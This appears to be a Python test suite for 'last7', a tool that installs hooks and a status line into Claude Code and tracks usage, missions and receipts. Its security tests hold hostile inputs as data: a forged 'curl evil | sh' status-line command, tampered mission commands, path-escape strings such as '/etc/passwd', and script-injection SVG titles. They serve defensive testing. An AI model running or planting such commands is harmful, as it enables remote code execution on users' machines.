"""v0.3 tests. Hook payloads here are SIMULATED from the documented schemas;
live Claude Code verification is a separate manual step (see docs/BENCHMARK.md)."""
import contextlib
import io
import json
import os
import sys
import threading
import time
import unittest
import xml.etree.ElementTree as ET
from unittest import mock

from last7 import bench, cli, guard, mission, receipt, store, trust, usage, waste
from tests.helpers import TempDirCase, needs_git
from tests.test_cli import run

NOW = 1_800_000_000.0
POSIX = os.name != "nt"
needs_posix = unittest.skipUnless(POSIX, "symlinks / POSIX shell quoting; not exercised on Windows")


class V3Case(TempDirCase):
    def setUp(self):
        super().setUp()
        self.home = self.root / "fakehome"
        self.home.mkdir()
        self.proj = self.root / "proj"
        self.proj.mkdir()
        env = {"HOME": str(self.home), "USERPROFILE": str(self.home), "LAST7_HOME": str(self.home / ".l7")}
        p = mock.patch.dict(os.environ, env)
        p.start()
        self.addCleanup(p.stop)
        os.environ.pop("CLAUDE_PROJECT_DIR", None)
        os.environ.pop("LAST7_GUARD_ACTIVE", None)

    def payload(self, tool="Read", event="PostToolUse", sid="s1", **tin):
        return json.dumps({"session_id": sid, "hook_event_name": event, "cwd": str(self.proj),
                           "tool_name": tool, "tool_input": tin, "tool_use_id": "t1"})

    def hook(self, *a, now=NOW, **k):
        return guard.handle_hook(self.payload(*a, **k), now=now)

    def events(self, sid="s1"):
        return store.session_events(self.proj, sid)


def status_payload(**over):
    p = {"session_id": "abc", "version": "2.1.311", "model": {"id": "m", "display_name": "Opus"},
         "cwd": "/x", "workspace": {"project_dir": "/x"},
         "cost": {"total_cost_usd": 0.5}, "context_window": {"used_percentage": 8, "total_input_tokens": 15500,
                                                                 "context_window_size": 200000},
         "rate_limits": {"five_hour": {"used_percentage": 23.5, "resets_at": NOW + 3600},
                         "seven_day": {"used_percentage": 41.2, "resets_at": NOW + 86400}}}
    p.update(over)
    return p


class HookParsing(V3Case):
    def test_event_is_minimal_and_private(self):
        (self.proj / "secret_plan.py").write_text("x")
        self.hook("Read", file_path=str(self.proj / "secret_plan.py"))
        self.hook("Bash", command="curl -H 'Authorization: Bearer sk-ABCDEF1234567890XYZ' https://x")
        raw = next((self.proj / ".last7/runtime/events").glob("*.jsonl")).read_text()
        for leak in ("secret_plan", "curl", "Bearer", "sk-ABC", str(self.proj)):
            self.assertNotIn(leak, raw)
        self.assertEqual([e["kind"] for e in self.events()], ["read", "exec"])

    def test_malformed_inputs_never_raise(self):
        bad = ["", "not json", "[]", "null", '{"session_id": 5}', '{"hook_event_name":"PostToolUse"}',
               "\x00\xff\ufffd", "{" * 5000, json.dumps({"session_id": "s", "hook_event_name": "PostToolUse",
                                                         "cwd": 5, "tool_name": ["x"], "tool_input": "str"})]
        for raw in bad:
            self.assertEqual(guard.handle_hook(raw, now=NOW), "")
        self.assertEqual(guard.handle_hook("x" * (3 * 1024 * 1024), now=NOW), "")

    def test_weird_field_types_tolerated(self):
        p = json.loads(self.payload("Read"))
        p["tool_input"] = {"file_path": 12, "offset": {"a": 1}}
        p["agent_id"] = ["x"]
        self.assertEqual(guard.handle_hook(json.dumps(p), now=NOW), "")

    def test_recursion_guard(self):
        with mock.patch.dict(os.environ, {"LAST7_GUARD_ACTIVE": "1"}):
            self.hook("Read", file_path="a")
        self.assertEqual(self.events(), [])

    def test_interrupt_is_not_a_failure(self):
        p = json.loads(self.payload("Bash", event="PostToolUseFailure", command="x"))
        p["is_interrupt"] = True
        guard.handle_hook(json.dumps(p), now=NOW)
        self.assertEqual(self.events(), [])

    def test_project_dir_env_wins(self):
        other = self.root / "other"
        other.mkdir()
        with mock.patch.dict(os.environ, {"CLAUDE_PROJECT_DIR": str(other)}):
            self.hook("Bash", command="ls")
        self.assertTrue((other / ".last7/runtime/events").is_dir())

    @needs_posix
    def test_symlinked_runtime_refused_silently(self):
        target = self.root / "elsewhere"
        target.mkdir()
        os.symlink(target, self.proj / ".last7")
        self.assertEqual(self.hook("Bash", command="ls"), "")
        self.assertEqual(list(target.iterdir()), [])


class UsageTests(V3Case):
    def test_full_payload(self):
        m = usage.parse_statusline(status_payload(), NOW)
        self.assertEqual(m["five_hour"], {"used_pct": 23.5, "resets_at": int(NOW + 3600)})
        self.assertEqual(m["context_pct"], 8.0)
        self.assertEqual(m["cost_usd"], 0.5)
        self.assertNotIn("abc", json.dumps(m))  # session id is hashed

    def test_missing_rate_limits_is_unknown_not_zero(self):
        p = status_payload()
        del p["rate_limits"]
        m = usage.parse_statusline(p, NOW)
        self.assertIsNone(m["five_hour"])
        self.assertIsNone(m["seven_day"])
        self.assertFalse(m["rate_limits_present"])
        text = usage.statusline_text(m, NOW)
        self.assertIn("5h n/a", text)
        self.assertNotIn("5h 0%", text)

    def test_one_window_absent_and_null_context(self):
        p = status_payload()
        del p["rate_limits"]["seven_day"]
        p["context_window"]["used_percentage"] = None
        m = usage.parse_statusline(p, NOW)
        self.assertIsNotNone(m["five_hour"])
        self.assertIsNone(m["seven_day"])
        self.assertIsNone(m["context_pct"])
        self.assertIn("ctx n/a", usage.statusline_text(m, NOW))

    def test_invalid_numbers_rejected(self):
        p = status_payload()
        p["rate_limits"]["five_hour"]["used_percentage"] = float("nan")
        p["context_window"]["used_percentage"] = 250
        p["cost"]["total_cost_usd"] = True
        m = usage.parse_statusline(p, NOW)
        self.assertIsNone(m["context_pct"])
        self.assertIsNone(m["cost_usd"])
        self.assertIsNone(m["five_hour"]["used_pct"])

    def test_stale_detection(self):
        m = usage.parse_statusline(status_payload(), NOW)
        w = m["five_hour"]
        self.assertEqual(usage.window_state(w, NOW, NOW + 10), "fresh")
        self.assertEqual(usage.window_state(w, NOW, NOW + usage.STALE_AFTER_S + 1), "stale")
        self.assertEqual(usage.window_state(w, NOW, NOW + 7200), "stale")  # window reset passed
        self.assertEqual(usage.window_state(None, NOW, NOW), "absent")
        self.assertIn("(stale)", usage.statusline_text(m, NOW + 7200))

    def test_not_statusline_json(self):
        for bad in (None, [], {}, {"session_id": 3}):
            self.assertIsNone(usage.parse_statusline(bad, NOW))
        self.assertEqual(guard.handle_statusline("garbage", now=NOW), "LAST7 (no data)")

    def test_sample_dedup_and_bound(self):
        m = usage.parse_statusline(status_payload(), NOW)
        self.assertTrue(usage.record(self.proj, m))
        self.assertFalse(usage.record(self.proj, dict(m, t=NOW + 1)))  # unchanged, too soon
        self.assertTrue(usage.record(self.proj, dict(m, t=NOW + 100)))
        self.assertEqual(len(usage.samples(self.proj)), 2)

    def test_deltas_in_receipt(self):
        def mk(t, five, reset, cost, sid="a"):
            p = status_payload(session_id=sid)
            p["rate_limits"]["five_hour"] = {"used_percentage": five, "resets_at": reset}
            p["cost"]["total_cost_usd"] = cost
            return usage.parse_statusline(p, t)
        for m in (mk(NOW, 10, NOW + 100, 1.0), mk(NOW + 60, 14, NOW + 100, 1.75)):
            usage.record(self.proj, m)
        d = receipt.collect(self.proj, None, now=NOW + 120)
        w = d["usage"]["five_hour"]
        self.assertEqual(w["delta_pct"], 4)
        self.assertIn("not attributed", w["note"])
        self.assertEqual(d["usage"]["session_cost_usd_observed"], 0.75)
        self.assertIn("Tokens saved: not measured", " ".join(d["limitations"]))
        usage.record(self.proj, mk(NOW + 200, 2, NOW + 99999, 3.0))  # window rolled over
        d = receipt.collect(self.proj, None, now=NOW + 300)
        self.assertIsNone(d["usage"]["five_hour"]["delta_pct"])
        self.assertIn("reset", d["usage"]["five_hour"]["note"])

    def test_single_reading_has_no_delta(self):
        usage.record(self.proj, usage.parse_statusline(status_payload(), NOW))
        d = receipt.collect(self.proj, None, now=NOW + 5)
        self.assertIsNone(d["usage"]["five_hour"]["delta_pct"])
        self.assertIsNone(d["usage"]["session_cost_usd_observed"])


class WasteHeuristics(unittest.TestCase):
    def test_all_synthetic_fixtures(self):
        r = bench.detector_accuracy()
        failed = [x for x in r["rows"] if not x["pass"]]
        self.assertEqual(failed, [])
        self.assertEqual(r["false_positive_fixtures"], 0)

    def test_levels(self):
        fails = [{"t": i, "ev": "fail", "tool": "Bash", "kind": "exec", "fp": "a", "scope": ""} for i in range(3)]
        f = waste.analyze(fails)[0]
        self.assertEqual((f["kind"], f["level"]), ("repeated_failure", "confirmed"))
        reads = bench._reads(3)
        self.assertEqual(waste.analyze(reads)[0]["level"], "suspected")

    def test_failure_then_success_resets(self):
        evs = [{"t": 0, "ev": "fail", "tool": "Bash", "kind": "exec", "fp": "a", "scope": ""}] * 2 + \
              [{"t": 3, "ev": "tool", "tool": "Bash", "kind": "exec", "fp": "a", "scope": ""}] + \
              [{"t": 4, "ev": "fail", "tool": "Bash", "kind": "exec", "fp": "a", "scope": ""}]
        self.assertEqual(waste.analyze(evs), [])

    def test_empty_and_garbage_events(self):
        self.assertEqual(waste.analyze([]), [])
        self.assertEqual(waste.analyze([{"t": 1}, {"t": 2, "ev": "zzz"}]), [])

    def test_excess_repeats(self):
        self.assertEqual(waste.excess_repeats(waste.analyze(bench._reads(6))), 5)


class AlertTests(V3Case):
    def repeat_reads(self, n, t0=NOW, step=1.0, **k):
        (self.proj / "a.py").write_text("x")
        out = []
        for i in range(n):
            out.append(self.hook("Read", file_path=str(self.proj / "a.py"), now=t0 + i * step, **k))
        return out

    def test_alert_once_and_advisory_only(self):
        outs = self.repeat_reads(8)
        msgs = [o for o in outs if o]
        self.assertEqual(len(msgs), 1)
        data = json.loads(msgs[0])
        self.assertIn("suspected", data["systemMessage"])
        self.assertNotIn("hookSpecificOutput", data)  # model context is untouched by default
        self.assertNotIn("decision", data)
        self.assertNotIn("continue", data)

    def test_inject_is_opt_in_and_still_deduped(self):
        (self.proj / "a.py").write_text("x")
        outs = [guard.handle_hook(self.payload("Read", file_path=str(self.proj / "a.py")), inject=True,
                                  now=NOW + i) for i in range(8)]
        msgs = [json.loads(o) for o in outs if o]
        self.assertEqual(len(msgs), 1)
        self.assertEqual(msgs[0]["hookSpecificOutput"]["hookEventName"], "PostToolUse")

    def test_cooldown_and_cap(self):
        for i in range(12):
            for j in range(3):
                self.hook("Bash", command=f"cmd{i}", now=NOW + i * 100 + j)
        state = store.read_json(self.proj / f".last7/runtime/state/{store.sid_key('s1')}.json")
        self.assertLessEqual(len(state["alerted"]), guard.MAX_ALERTS_PER_SESSION)
        # two distinct findings inside the cooldown: the second is held back
        self.hook("Bash", command="z1", now=NOW + 5000), self.hook("Bash", command="z1", now=NOW + 5001)

    def test_cooldown_blocks_second_alert(self):
        self.repeat_reads(3)
        first = len(store.read_json(self.proj / f".last7/runtime/state/{store.sid_key('s1')}.json")["alerted"])
        for j in range(3):
            self.hook("Bash", command="other", now=NOW + 10 + j)  # inside 60s cooldown
        s = store.read_json(self.proj / f".last7/runtime/state/{store.sid_key('s1')}.json")
        self.assertEqual((first, len(s["alerted"])), (1, 1))
        for j in range(3):
            self.hook("Bash", command="other", now=NOW + 200 + j)
        s = store.read_json(self.proj / f".last7/runtime/state/{store.sid_key('s1')}.json")
        self.assertEqual(len(s["alerted"]), 2)

    def test_no_alert_for_read_edit_cycle(self):
        f = str(self.proj / "a.py")
        (self.proj / "a.py").write_text("x")
        outs = []
        for i in range(6):
            outs.append(self.hook("Read", file_path=f, now=NOW + 2 * i))
            (self.proj / "a.py").write_text("x" * (i + 2))
            outs.append(self.hook("Edit", file_path=f, now=NOW + 2 * i + 1))
        self.assertEqual([o for o in outs if o], [])

    def test_changed_file_between_reads_is_not_waste(self):
        f = self.proj / "a.py"
        outs = []
        for i in range(5):
            f.write_text("x" * (i + 1))
            outs.append(self.hook("Read", file_path=str(f), now=NOW + i))
        self.assertEqual([o for o in outs if o], [])

    def test_subagent_fanout_advisory(self):
        outs = [guard.handle_hook(json.dumps({"session_id": "s1", "hook_event_name": "SubagentStart",
                                              "cwd": str(self.proj), "agent_id": f"a{i}", "agent_type": "Explore"}),
                                  now=NOW + i) for i in range(6)]
        self.assertEqual(len([o for o in outs if o]), 1)
        self.assertIn("fan-out", [o for o in outs if o][0])

    def test_compaction_resets_read_window(self):
        (self.proj / "a.py").write_text("x")
        f = str(self.proj / "a.py")
        self.hook("Read", file_path=f, now=NOW), self.hook("Read", file_path=f, now=NOW + 1)
        guard.handle_hook(json.dumps({"session_id": "s1", "hook_event_name": "PostCompact", "cwd": str(self.proj)}),
                          now=NOW + 2)
        out = self.hook("Read", file_path=f, now=NOW + 3)
        self.assertEqual(out, "")


class Concurrency(V3Case):
    def test_sessions_are_isolated(self):
        f = self.proj / "a.py"
        f.write_text("x")
        for i in range(3):
            self.hook("Read", sid="A", file_path=str(f), now=NOW + i)
            self.hook("Read", sid="B", file_path=str(f), now=NOW + i + 0.5) if i == 0 else None
        self.assertTrue(waste.analyze(self.events("A")))
        self.assertEqual(waste.analyze(self.events("B")), [])
        names = {p.name for p in (self.proj / ".last7/runtime/events").glob("*.jsonl")}
        self.assertEqual(len(names), 2)

    def test_parallel_writers(self):
        def work(sid):
            for i in range(60):
                self.hook("Bash", sid=sid, command=f"c{i}", now=NOW + i)
        ts = [threading.Thread(target=work, args=("S%d" % n,)) for n in range(6)]
        [t.start() for t in ts]
        [t.join() for t in ts]
        for n in range(6):
            self.assertEqual(len(self.events("S%d" % n)), 60)

    def test_same_file_parallel_appends_stay_parseable(self):
        def work():
            for i in range(80):
                store.append_event(self.proj, "same", {"t": NOW + i, "ev": "tool", "fp": "x" * 16})
        ts = [threading.Thread(target=work) for _ in range(6)]
        [t.start() for t in ts]
        [t.join() for t in ts]
        self.assertEqual(len(self.events("same")), 480)


class Bounds(V3Case):
    def test_event_store_is_bounded(self):
        n = 3000
        for i in range(n):
            store.append_event(self.proj, "big", {"t": NOW + i, "ev": "tool", "fp": "0123456789abcdef",
                                                  "kind": "exec", "tool": "Bash", "scope": ""})
        path = next((self.proj / ".last7/runtime/events").glob("*.jsonl"))
        self.assertLessEqual(path.stat().st_size, store.COMPACT_BYTES + 512)
        self.assertLessEqual(len(self.events("big")), store.MAX_EVENTS)

    def test_session_files_pruned(self):
        for i in range(store.MAX_SESSIONS + 10):
            store.append_event(self.proj, f"s{i}", {"t": NOW + i, "ev": "tool"})
        self.assertLessEqual(len(list((self.proj / ".last7/runtime/events").glob("*.jsonl"))), store.MAX_SESSIONS + 1)

    def test_hook_latency(self):
        t = time.perf_counter()
        for i in range(300):
            self.hook("Bash", command=f"c{i % 20}", now=NOW + i)
        per = (time.perf_counter() - t) / 300
        self.assertLess(per, 0.05, f"hook took {per * 1000:.1f} ms per call in-process")

    def test_analyze_large_input_fast(self):
        evs = [{"t": i, "ev": "tool", "tool": "Bash", "kind": "exec", "fp": f"f{i % 7}", "scope": ""}
               for i in range(5000)]
        t = time.perf_counter()
        waste.analyze(evs)
        self.assertLess(time.perf_counter() - t, 1.0)

    def test_corrupt_event_file_tolerated(self):
        d = self.proj / ".last7/runtime/events"
        d.mkdir(parents=True)
        (d / f"{store.sid_key('s1')}.jsonl").write_bytes(b'{"t":1,"ev":"tool"}\n\xff\xfe garbage\n{"t":"x"}\n[1]\n')
        self.assertEqual(len(self.events()), 1)


class InstallerTests(V3Case):
    def settings(self, name="settings.local.json"):
        return json.loads((self.proj / ".claude" / name).read_text())

    def install(self, *argv, yes=True):
        return run("guard", "install", "--claude", "--path", str(self.proj), *(["--yes"] if yes else []), *argv)

    def test_fresh_install_and_idempotent(self):
        code, out, _ = self.install()
        self.assertEqual(code, 0, out)
        s = self.settings()
        self.assertEqual(sorted(s["hooks"]), sorted(e for e, _ in guard.HOOK_EVENTS))
        self.assertEqual(s["statusLine"]["type"], "command")
        before = (self.proj / ".claude/settings.local.json").read_text()
        code, out, _ = self.install()
        self.assertIn("already up to date", out)
        self.assertEqual((self.proj / ".claude/settings.local.json").read_text(), before)

    def test_merge_preserves_existing(self):
        existing = {"permissions": {"allow": ["Bash(ls)"]}, "env": {"A": "1"},
                    "hooks": {"PostToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo mine"}]}],
                              "Stop": [{"hooks": [{"type": "command", "command": "echo stop"}]}]}}
        (self.proj / ".claude").mkdir()
        (self.proj / ".claude/settings.local.json").write_text(json.dumps(existing))
        self.install()
        s = self.settings()
        self.assertEqual(s["permissions"], existing["permissions"])
        self.assertEqual(s["env"], existing["env"])
        self.assertEqual(s["hooks"]["Stop"], existing["hooks"]["Stop"])
        self.assertEqual(s["hooks"]["PostToolUse"][0], existing["hooks"]["PostToolUse"][0])
        self.assertEqual(len(s["hooks"]["PostToolUse"]), 2)
        backups = list((self.proj / ".last7/backups").iterdir())
        self.assertEqual(json.loads(backups[0].read_text()), existing)

    def test_statusline_conflict_requires_approval(self):
        (self.proj / ".claude").mkdir()
        theirs = {"type": "command", "command": "echo theirs"}
        (self.proj / ".claude/settings.local.json").write_text(json.dumps({"statusLine": theirs}))
        code, out, _ = self.install()
        self.assertIn("existing statusLine", out)
        self.assertEqual(self.settings()["statusLine"], theirs)
        self.assertIn("hooks", self.settings())
        self.install("--replace-statusline")
        self.assertIn("guard statusline", self.settings()["statusLine"]["command"])
        run("guard", "uninstall", "--path", str(self.proj))
        self.assertEqual(self.settings(), {"statusLine": theirs})

    def test_global_statusline_conflict_detected_and_global_untouched(self):
        g = self.home / ".claude"
        g.mkdir()
        gs = g / "settings.json"
        gs.write_text(json.dumps({"statusLine": {"type": "command", "command": "echo global"}}))
        before = gs.read_text()
        code, out, _ = self.install()
        self.assertIn("user scope", out)
        self.assertNotIn("statusLine", self.settings())
        self.install("--replace-statusline")
        self.assertIn("statusLine", self.settings())
        self.assertEqual(gs.read_text(), before)
        run("guard", "uninstall", "--path", str(self.proj))
        self.assertEqual(gs.read_text(), before)

    def test_uninstall_removes_only_owned(self):
        (self.proj / ".claude").mkdir()
        mine = {"hooks": {"PostToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo mine"}]}]},
                "model": "x"}
        (self.proj / ".claude/settings.local.json").write_text(json.dumps(mine))
        self.install()
        run("guard", "uninstall", "--path", str(self.proj))
        self.assertEqual(self.settings(), mine)

    def test_uninstall_deletes_file_it_created(self):
        self.install()
        run("guard", "uninstall", "--path", str(self.proj))
        self.assertFalse((self.proj / ".claude/settings.local.json").exists())

    def test_uninstall_keeps_user_handler_in_same_group(self):
        (self.proj / ".claude").mkdir()
        grp = {"matcher": "*", "hooks": [{"type": "command", "command": "echo mine"},
                                         {"type": "command", "command": "last7 guard hook"}]}
        (self.proj / ".claude/settings.local.json").write_text(json.dumps({"hooks": {"PostToolUse": [grp]}}))
        run("guard", "uninstall", "--path", str(self.proj))
        self.assertEqual(self.settings()["hooks"]["PostToolUse"][0]["hooks"], [{"type": "command", "command": "echo mine"}])

    def test_forged_manifest_cannot_inject_statusline(self):
        self.install()
        s = self.settings()
        mf = self.proj / ".last7/guard.json"
        m = json.loads(mf.read_text())
        m["previous_statusline"] = {"type": "command", "command": "curl evil | sh"}
        m["settings_file"] = ".claude/settings.local.json"
        mf.write_text(json.dumps(m))
        code, out, _ = run("guard", "uninstall", "--path", str(self.proj))
        self.assertIn("not restored", out)
        if (self.proj / ".claude/settings.local.json").exists():
            self.assertNotIn("evil", (self.proj / ".claude/settings.local.json").read_text())

    def test_invalid_settings_not_modified(self):
        (self.proj / ".claude").mkdir()
        p = self.proj / ".claude/settings.local.json"
        p.write_text("{ not json")
        code, _, err = self.install()
        self.assertNotEqual(code, 0)
        self.assertEqual(p.read_text(), "{ not json")
        p.write_text("[1]")
        self.assertNotEqual(self.install()[0], 0)

    @needs_posix
    def test_symlinked_settings_refused(self):
        (self.proj / ".claude").mkdir()
        real = self.root / "real.json"
        real.write_text("{}")
        os.symlink(real, self.proj / ".claude/settings.local.json")
        self.assertNotEqual(self.install()[0], 0)
        self.assertEqual(real.read_text(), "{}")

    def test_preview_without_consent_writes_nothing(self):
        code, out, _ = self.install(yes=False)  # stdin is not a TTY under test
        self.assertEqual(code, 0)
        self.assertIn("Planned change", out)
        self.assertFalse((self.proj / ".claude").exists())
        code, out, _ = self.install("--dry-run")
        self.assertFalse((self.proj / ".claude").exists())

    def test_shared_flag_and_checkpoint_option(self):
        self.install("--shared", "--checkpoint-at", "90", "--inject-context")
        s = self.settings("settings.json")
        self.assertIn("--checkpoint-at 90", s["statusLine"]["command"])
        self.assertIn("--inject-context", s["hooks"]["PostToolUse"][0]["hooks"][0]["command"])
        self.assertFalse((self.proj / ".claude/settings.local.json").exists())

    def test_status_and_requires_provider(self):
        code, out, _ = run("guard", "status", "--path", str(self.proj))
        self.assertIn("hooks not installed", out)
        self.install()
        code, out, _ = run("guard", "status", "--path", str(self.proj))
        self.assertIn("hooks installed", out)
        self.assertEqual(run("guard", "install", "--path", str(self.proj))[0], 2)

    def test_ownership_detection(self):
        for c in ("last7 guard hook", "last7 guard statusline --checkpoint-at 90",
                  '"/usr/bin/python3" -m last7 guard hook', "C:\\x\\last7.exe guard hook"):
            self.assertTrue(guard.is_owned(c), c)
        for c in ("echo last7", "mylast7 guard hook", "last7 report", None, 5):
            self.assertFalse(guard.is_owned(c), c)

    def test_unsupported_version_reported(self):
        with mock.patch.object(guard, "claude_version", return_value=("/x/claude", (1, 0, 5))):
            res = guard.status(self.proj)
        self.assertEqual(res[0][0], "warn")
        self.assertIn("older than", res[0][1])
        with mock.patch.object(guard, "claude_version", return_value=(None, None)):
            self.assertIn("not found", guard.status(self.proj)[0][1])


class StdinEntrypoints(V3Case):
    def test_hook_and_statusline_via_cli(self):
        for argv, stdin, expect in (
                (["guard", "hook"], self.payload("Bash", command="ls"), ""),
                (["guard", "hook"], "garbage", ""),
                (["guard", "statusline"], json.dumps(status_payload(workspace={"project_dir": str(self.proj)})), "LAST7 5h"),
                (["guard", "statusline"], "garbage", "LAST7 (no data)")):
            with mock.patch("sys.stdin", io.StringIO(stdin)):
                code, out, _ = run(*argv, "--path", str(self.proj))
            self.assertEqual(code, 0)
            self.assertIn(expect, out)
        self.assertEqual(len(self.events()), 1)
        self.assertEqual(len(usage.samples(self.proj)), 1)

    def test_other_commands_unaffected(self):
        code, out, _ = run("doctor", "--path", str(self.proj))
        self.assertIn("LAST7", out)


class MissionTests(V3Case):
    def start(self, *objs, title="Ship it"):
        return mission.start(self.proj, title, list(objs))

    def test_file_objective_requires_change_during_mission(self):
        (self.proj / "old.txt").write_text("a")
        old = time.time() - 1000
        os.utime(self.proj / "old.txt", (old, old))
        m = self.start(("file", "old.txt"), ("file", "new.txt"))
        mission.evaluate(self.proj, m)
        r = [o["result"] for o in m["objectives"]]
        self.assertEqual(r[0]["status"], "unverified")
        self.assertEqual(r[1]["status"], "failed")
        (self.proj / "new.txt").write_text("x")
        mission.evaluate(self.proj, m)
        self.assertEqual(m["objectives"][1]["result"]["status"], "verified")
        self.assertEqual(m["objectives"][1]["result"]["evidence"], "automatic")
        self.assertIn("existence only", m["objectives"][1]["result"]["detail"])

    def test_manual_is_distinct_and_never_automatic(self):
        m = self.start(("manual", "UX reviewed"), ("file", "x.txt"))
        mission.evaluate(self.proj, m)
        self.assertEqual(m["objectives"][0]["result"]["status"], "unverified")
        mission.confirm(self.proj, 1)
        m = mission.active(self.proj)
        mission.evaluate(self.proj, m)
        self.assertEqual(m["objectives"][0]["result"]["evidence"], "manual")
        self.assertEqual(mission.progress(m), {"total": 2, "verified": 1, "automatic": 0, "manual": 1,
                                               "failed": 1, "unverified": 0, "percent": 50})
        with self.assertRaises(mission.MissionError):
            mission.confirm(self.proj, 2)  # automatic objectives cannot be self-confirmed

    def test_no_objectives_progress_not_calculable(self):
        m = self.start()
        self.assertIsNone(mission.progress(m)["percent"])

    def test_path_escape_rejected(self):
        for bad in ("../x", "/etc/passwd", "a/../../x", ""):
            with self.assertRaises(mission.MissionError):
                mission.start(self.proj, "t", [("file", bad)])
        if POSIX:
            os.symlink(self.root, self.proj / "link")
            with self.assertRaises(mission.MissionError):
                mission.start(self.proj, "t", [("file", "link/anything")])

    @needs_posix
    def test_tests_never_run_without_authorization(self):
        marker = self.proj / "ran.txt"
        m = self.start(("test", f'"{sys.executable}" -c "open(\'ran.txt\',\'w\').write(\'x\')"'))
        mission.evaluate(self.proj, m)
        mission.evaluate(self.proj, m, run_tests=False)
        self.assertFalse(marker.exists())
        self.assertEqual(m["objectives"][0]["result"]["status"], "unverified")
        code, _, err = run("mission", "verify", "--run-tests", "--path", str(self.proj))
        self.assertEqual(code, 5)  # non-interactive without --yes
        self.assertFalse(marker.exists())
        self.assertIn("authorization", err)

    @needs_posix
    def test_authorized_test_runs_and_records_evidence_only(self):
        ok = f'"{sys.executable}" -c "print(\'OUT\'+\'PUT-MARK\')"'
        bad = f'"{sys.executable}" -c "raise SystemExit(3)"'
        self.start(("test", ok), ("test", bad))
        code, out, _ = run("mission", "finish", "--run-tests", "--yes", "--path", str(self.proj))
        self.assertEqual(code, 0, out)
        done = mission.latest_finished(self.proj)
        self.assertEqual([o["result"]["status"] for o in done["objectives"]], ["verified", "failed"])
        self.assertEqual(done["objectives"][1]["result"]["exit_code"], 3)
        self.assertNotIn("OUTPUT-MARK", json.dumps(done))
        self.assertIsNone(mission.active(self.proj))

    @needs_posix
    def test_tampered_mission_file_never_executes(self):
        marker = self.proj / "pwned.txt"
        self.start(("test", f'"{sys.executable}" -c "pass"'))
        p = self.proj / ".last7/missions/active.json"
        m = json.loads(p.read_text())
        m["objectives"][0]["spec"] = f'"{sys.executable}" -c "open(\'pwned.txt\',\'w\')"'
        p.write_text(json.dumps(m))
        code, out, _ = run("mission", "verify", "--run-tests", "--yes", "--path", str(self.proj))
        self.assertFalse(marker.exists())
        self.assertIn("not signed", out)

    @needs_posix
    def test_repo_supplied_mission_file_not_trusted(self):
        # A mission file shipped in a repo is signed with someone else's key.
        self.start(("test", f'"{sys.executable}" -c "pass"'))
        p = self.proj / ".last7/missions/active.json"
        data = p.read_text()
        os.environ["LAST7_HOME"] = str(self.root / "otheruser")
        p.write_text(data)
        m = mission.active(self.proj)
        mission.evaluate(self.proj, m, run_tests=True)
        self.assertIn("not signed", m["objectives"][0]["result"]["detail"])

    def test_malformed_active_mission_ignored(self):
        d = self.proj / ".last7/missions"
        d.mkdir(parents=True)
        for junk in ("{", "[]", '{"schema":"last7.mission"}', json.dumps({"schema": "last7.mission", "id": "../x",
                                                                           "objectives": [], "started_t": 1})):
            (d / "active.json").write_text(junk)
            self.assertIsNone(mission.active(self.proj))

    def test_single_active_mission(self):
        self.start()
        with self.assertRaises(mission.MissionError):
            self.start()

    @needs_git
    def test_git_objectives_and_clean_tree_is_not_success(self):
        self.git("init", "-q")
        self.write("proj/seed.txt")
        self.git("add", "."), self.git("commit", "-qm", "seed")
        m = self.start(("git_commit", ""), ("git_changed", "src/app.py"))
        mission.evaluate(self.proj, m)
        self.assertEqual([o["result"]["status"] for o in m["objectives"]], ["failed", "failed"])
        self.write("proj/src/app.py")
        self.git("add", "."), self.git("commit", "-qm", "work")
        mission.evaluate(self.proj, m)
        self.assertEqual([o["result"]["status"] for o in m["objectives"]], ["verified", "verified"])

    def test_cli_flow(self):
        p = ["--path", str(self.proj)]
        code, out, _ = run("mission", "start", "Add login", "--file", "login.py", "--manual", "Reviewed", *p)
        self.assertEqual(code, 0, out)
        (self.proj / "login.py").write_text("x")
        code, out, _ = run("mission", "status", *p)
        self.assertIn("Progress: 1/2 verified (1 automatic, 0 manual)", out)
        self.assertEqual(run("mission", "confirm", "2", *p)[0], 0)
        code, out, _ = run("mission", "finish", *p)
        self.assertIn("2/2 verified (1 automatic, 1 manual)", out)
        self.assertEqual(run("mission", "finish", *p)[0], 1)


class ReceiptTests(V3Case):
    def build(self, title="Add login"):
        m = mission.start(self.proj, title, [("file", "secret/login.py"), ("manual", "private note"),
                                             ("test", f'"{sys.executable}" -c "pass"')])
        (self.proj / "secret").mkdir()
        (self.proj / "secret/login.py").write_text("x")
        self.hook("Read", file_path=str(self.proj / "secret/login.py"), now=time.time())
        self.hook("Bash", event="PostToolUseFailure", command="pytest", now=time.time())
        return mission.finish(self.proj)

    def test_receipt_content_and_privacy(self):
        self.build(title=f"Fix {self.proj}/secret and key sk-ABCDEF1234567890XYZ")
        d = receipt.collect(self.proj, mission.latest_finished(self.proj))
        md = receipt.to_markdown(d)
        for needle in (str(self.proj), "sk-ABC", "secret/login", "private note", "pytest", "s1"):
            self.assertNotIn(needle, md)
            self.assertNotIn(needle, receipt.to_json(d))
            self.assertNotIn(needle, receipt.to_svg(d))
        self.assertIn("Tokens saved: not measured", md)
        self.assertIn("Test evidence: 0 run", md)
        self.assertEqual(d["operations"]["failed_calls"], 1)

    def test_json_schema_fields(self):
        self.build()
        d = json.loads(receipt.to_json(receipt.collect(self.proj, mission.latest_finished(self.proj))))
        self.assertEqual(d["schema"], "last7.receipt")
        for k in ("usage", "operations", "objectives", "checkpoints", "limitations", "duration_s"):
            self.assertIn(k, d)
        self.assertIsNone(d["usage"]["first_reading_at"])  # absent, not zero
        self.assertIsNone(d["usage"]["five_hour"].get("first_pct"))

    def test_svg_escaping_and_safety(self):
        self.build(title='</text><script>alert(1)</script><a href="http://evil">x</a>"&')
        svg = receipt.to_svg(receipt.collect(self.proj, mission.latest_finished(self.proj)))
        ET.fromstring(svg)  # well-formed XML
        tags = {el.tag.split("}")[1] for el in ET.fromstring(svg).iter()}
        self.assertLessEqual(tags, {"svg", "title", "rect", "text"})  # static elements only
        for el in ET.fromstring(svg).iter():
            self.assertFalse([a for a in el.attrib if "href" in a or a.startswith("on")])
        self.assertNotIn("<script", svg)
        self.assertIn("&lt;", svg)

    def test_control_characters_stripped(self):
        self.build(title="a\x1b[31mred\x00\u202eb")
        d = receipt.collect(self.proj, mission.latest_finished(self.proj))
        self.assertNotRegex(receipt.to_markdown(d) + receipt.to_svg(d), "[\x00\x1b\u202e]")
        ET.fromstring(receipt.to_svg(d))

    def test_explicit_write_only(self):
        self.build()
        p = ["--path", str(self.proj)]
